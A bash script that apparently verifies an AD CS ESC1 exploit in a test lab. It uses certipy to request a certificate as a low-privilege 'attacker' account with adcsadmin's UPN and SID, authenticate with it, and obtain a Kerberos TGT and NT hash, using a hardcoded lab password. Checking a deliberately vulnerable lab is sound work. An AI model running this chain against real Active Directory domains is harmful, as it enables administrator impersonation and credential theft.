#!/usr/bin/env bash
# ESC1 verifier.
# Exit 0: TGT for adcsadmin obtained. Exit 1: exploit failed. Exit 2: lab unhealthy.
set -euo pipefail

DOMAIN="${DOMAIN:-corp.test}"
DC_IP="${DC_IP:-10.213.1.10}"
CA_IP="${CA_IP:-10.213.1.11}"
PASS="${LAB_PASSWORD:-Passw0rd!}"
TEMPLATE="${TEMPLATE:-User}"
CA_NAME="${CA_NAME:-CORP-CA}"

fail_unhealthy() { echo "[verify] unhealthy: $*" >&2; exit 2; }
fail_exploit()   { echo "[verify] exploit failed: $*" >&2; exit 1; }

command -v certipy >/dev/null 2>&1 || fail_unhealthy "certipy is not on PATH"

# The DC must be reachable before we can distinguish a lab failure from an
# exploit failure.
if ! timeout 5 bash -c "</dev/tcp/${DC_IP}/389" 2>/dev/null; then
  fail_unhealthy "cannot reach ${DC_IP}:389"
fi

WORK="$(mktemp -d "${TMPDIR:-/tmp}/adcs-verify.XXXXXX")"
trap 'rm -rf "$WORK"' EXIT
cd "$WORK"

# Read adcsadmin's SID; it is not RID 500.
SID="$(certipy account -u "adcsadmin@${DOMAIN}" -p "$PASS" -dc-ip "$DC_IP" \
  -ldap-scheme ldap -user adcsadmin read 2>/dev/null \
  | awk -F': *' '/objectSid/{print $2; exit}' | tr -d '\r')"

if [[ -z "${SID}" ]]; then
  SID="$(certipy account -u "adcsadmin@${DOMAIN}" -p "$PASS" -dc-ip "$DC_IP" \
    -ldap-scheme ldap -user adcsadmin read 2>/dev/null \
    | grep -oE 'S-1-5-21-[0-9-]+' | head -1 || true)"
fi

[[ -n "${SID}" ]] || fail_unhealthy "could not read adcsadmin SID"

echo "[verify] adcsadmin SID: ${SID}"

if ! certipy req -u "attacker@${DOMAIN}" -p "$PASS" -dc-ip "$DC_IP" \
  -target "$CA_IP" -ca "$CA_NAME" -template "$TEMPLATE" \
  -upn "adcsadmin@${DOMAIN}" -sid "$SID"; then
  fail_exploit "certificate request denied"
fi

if [[ ! -f adcsadmin.pfx ]]; then
  fail_exploit "certipy did not produce adcsadmin.pfx"
fi

if ! certipy auth -pfx adcsadmin.pfx -dc-ip "$DC_IP"; then
  if [[ ! -f adcsadmin.ccache ]]; then
    fail_exploit "authentication with the issued certificate failed"
  fi
  echo "[verify] warning: TGT obtained, but NT hash retrieval failed" >&2
fi

if [[ ! -f adcsadmin.ccache ]]; then
  fail_exploit "no Kerberos credential cache produced"
fi

echo "[verify] success: TGT for adcsadmin obtained"
